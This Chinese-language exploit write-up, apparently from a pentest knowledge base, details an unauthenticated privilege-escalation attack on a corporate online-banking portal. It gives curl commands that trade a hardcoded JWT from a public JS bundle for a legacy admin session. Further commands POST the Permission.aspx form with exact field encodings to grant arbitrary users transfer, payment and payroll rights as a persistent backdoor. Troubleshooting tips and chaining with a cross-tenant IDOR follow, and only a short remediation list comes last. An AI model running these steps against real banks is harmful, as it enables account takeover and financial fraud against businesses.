# legacy Permission.aspx：匿名 legacy 会话未授权改写企业账户权限矩阵

## 漏洞原理
企业网银 `/obe/` SPA 与同 host 的 legacy ASP.NET WebForms 管理端共用一套会话体系：
`/obe/api/usuarios/legacy-token` 接受一个**从公开 SPA bundle 里拿到的硬编码 JWT**，
直接签发 legacy 管理会话（`ASP.NET_SessionId` + `ICBOWebLogin`），不校验角色、不校验企业归属。

管理页 `/Pages/Administration/Permission.aspx`（页面 title=`Permisos`）对这一会话
**不做任何管理权限校验**，照常渲染「用户 × 账户 × 操作组」三维权限矩阵与
DevExpress `ASPxGridView` 回发契约，并在 `btnAddPermission` 回发时把选择结果
写进服务端权限矩阵落库，全程无 CDA（交易二次签名）。

结果：零账号可为任意用户对任意企业账户授予 32 类账户操作权限
（转账、付款、代发工资、eCheq、Cash Pooling 等），把越权配置**持久化**。

## 前置条件
1. 目标是 OBE 形态企业网银：`/obe/` SPA + `/Pages/Administration/*.aspx` legacy 管理端 + `/obe/api/usuarios/legacy-token`。
2. 能从 `/obe/` 公开 JS bundle 提取硬编码 HS256 JWT（生产 token，`exp` 往往在十几年后）。
   已登录的任意企业账号也可替代该 JWT。
3. 零口令、零真实客户账号。
4. 本机有系统代理 / Clash fake-ip 时**必须直连**：`curl --noproxy '*'`、`requests.Session().trust_env = False`，
   否则代理页会造出假 200 / 假 404。限速 ≥3s/请求。

## Step 0 — 换 legacy 管理会话
```bash
export HOST=empresas.example-bank.com
curl -sS --noproxy '*' -i "https://$HOST/obe/api/usuarios/legacy-token" \
  -H "Authorization: <PUBLIC_BUNDLE_JWT>" \
  -H 'Accept: application/json'
```
期望 200：
```json
{"cookies":["ASP.NET_SessionId=...","ICBOWebLogin=..."],"debeCambiarContrasenia":true}
```
注意：请求头是 `Authorization: <JWT>`，**不加 `Bearer `**。
两个 cookie 必须同时带上，只带 `ASP.NET_SessionId` 会被打回登录页。

## Step 1 — 取表单契约与基线（判据：管理页对匿名会话开放）
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  "https://$HOST/Pages/Administration/Permission.aspx" -o perm_get.html
```
成立判据：
- HTTP 200，页面 title 含 `Permisos`（本例约 452KB）；
- 含 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` / `__EVENTVALIDATION`；
- 含四个 DevExpress 网格隐藏域：
  `ctl00$MainHolder$PermisosControl$userGrid$DXSelInput`、
  `$AccountGrid$DXSelInput`、`$OperationGroupsGrid$DXSelInput`、`$PermissionsGrid$DXSelInput`，
  以及各自的 `DXCallbackState`。

记下 `PermissionsGrid` 当前行数作为**基线**（本例 176 行）。
取 `__VIEWSTATE` 时注意它是多行值，直接原样放进 `--data-urlencode`。

## Step 2 — 授予权限（写）
每次 POST 前**重新 GET 一次**取最新的 `__VIEWSTATE` / `__EVENTVALIDATION`。

```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "__VIEWSTATE=$VIEWSTATE" \
  --data-urlencode "__VIEWSTATEGENERATOR=$VSGEN" \
  --data-urlencode "__EVENTVALIDATION=$EVENTVALIDATION" \
  --data-urlencode "__EVENTTARGET=ctl00\$MainHolder\$btnAddPermission" \
  --data-urlencode "__EVENTARGUMENT=" \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$userGrid$DXSelInput=<USER_SEL>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$userGrid$DXCallbackState=<原值>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$AccountGrid$DXSelInput=<ACCT_SEL>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$AccountGrid$DXCallbackState=<原值>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$OperationGroupsGrid$DXSelInput=<OP_SEL>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$OperationGroupsGrid$DXCallbackState=<原值>' \
  --data-urlencode 'ctl00$MainHolder$PermisosControl$PermissionsGrid$DXSelInput=<原值>' \
  "https://$HOST/Pages/Administration/Permission.aspx" -o perm_add_result.html
```

`DXSelInput` 位序说明（**关键，错了就是 200 但不落库**）：
- `userGrid$DXSelInput`：按目标用户在用户网格里的行序逐位 `T`/`F`（`T`=选中）。
  只授权一个用户时通常是单字符 `T`。
- `AccountGrid$DXSelInput`：按账户网格行序逐位 `T`/`F`，如 `FT` = 第 1 行（下标 1）选中。
- `OperationGroupsGrid$DXSelInput`：32 位字符串，对应 32 类操作组；
  要授予的位改成 `T`，其余保留原值/F。例如第 19 位改 `T` 即授予 `Notificaciones`。
- `PermissionsGrid$DXSelInput` 与三个 `DXCallbackState` **原值回传**，不要自造。

成立判据：
- HTTP 200；
- `PermissionsGrid` 行数由基线 +1（本例 176 → 177，响应约 456KB）；
- 新增行完整回显 `[复选框, 用户名, 姓, 账户号, 账户类型, ?, 权限名]`。

## Step 3 — 去重对照（必做，排除「回显假象」）
把 `OperationGroupsGrid$DXSelInput` 改选该用户**已具备**的权限再提交：
- 期望 200 且 `PermissionsGrid` 行数**不变**（服务端静默去重，不报错）。
- 只有「对照不变 + 目标权限 +1」同时成立，才算真实新增落库。

## Step 4 — 边界：本写面不能升级为改密
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  "https://$HOST/Pages/Administration/ConfigurePasswords.aspx?PageLinkData=<n>" -o claves.html
grep -o 'id="ctl00_MainHolder_rdBtn_change"[^>]*' claves.html
```
若回显 `type="radio" ... disabled="disabled"`（仅 `rdBtn_lock`/`rdBtn_unlock` 可用），
说明权限函数集**不含任何改密/凭据类权限**，本写面无法绕过 CDA 去改口令。

## 失败常见原因
- 代理 / fake-ip 造成假 200、假 404 —— 第一嫌疑，一律 `--noproxy '*'`。
- 只带 `ASP.NET_SessionId`，漏 `ICBOWebLogin` → 被打回登录页（200 但是登录页 HTML）。
- `__VIEWSTATE` / `__EVENTVALIDATION` 用了上一次 POST 的旧值 → 整页回发但不保存。
- `DXSelInput` 位序错（从 0 起按网格行序）、漏传某个网格的 `DXCallbackState` → 200 但行数不变。
- 行数统计口径未区分「同一用户多账户多行」，误判 +1。
- 加 `Bearer ` 前缀调 `legacy-token` → 401。

## 影响面
- 可任意授予（推测亦可删除）32 类账户操作权限，涵盖转账、付款、代发工资、eCheq、Cash Pooling 等。
- 攻击者无需任何账号即可把越权配置固化，构成持久后门；后续若拿到该用户口令，
  即直接继承这些被授予的账户操作能力。
- 授权行为无 CDA、无二次确认，受害者侧无提示。

## 关联打法
同 host 的 `/Pages/Administration/UpdateAccount.aspx?PageLinkData=<n>` 是**全局账户行号**
的跨企业 IDOR（见 KB `obe-legacy-updateaccount-pagelinkdata-cross-tenant-idor`）：
可先按行号测绘出目标企业的真实账户与行序，再回到本页按行序定向授权。

## 修复要点
- legacy 管理页做页面级授权 + 按会话企业/角色强校验，禁止 SPA 会话直通管理端。
- `legacy-token` 不得签发管理会话；公开 bundle 内的 JWT 立即移除并轮换。
- 权限矩阵写操作加 CDA 二次确认、服务端审计与告警。
- `DXSelInput` 只是客户端选择状态，服务端必须重新校验「操作者是否有权对该用户/账户授权」。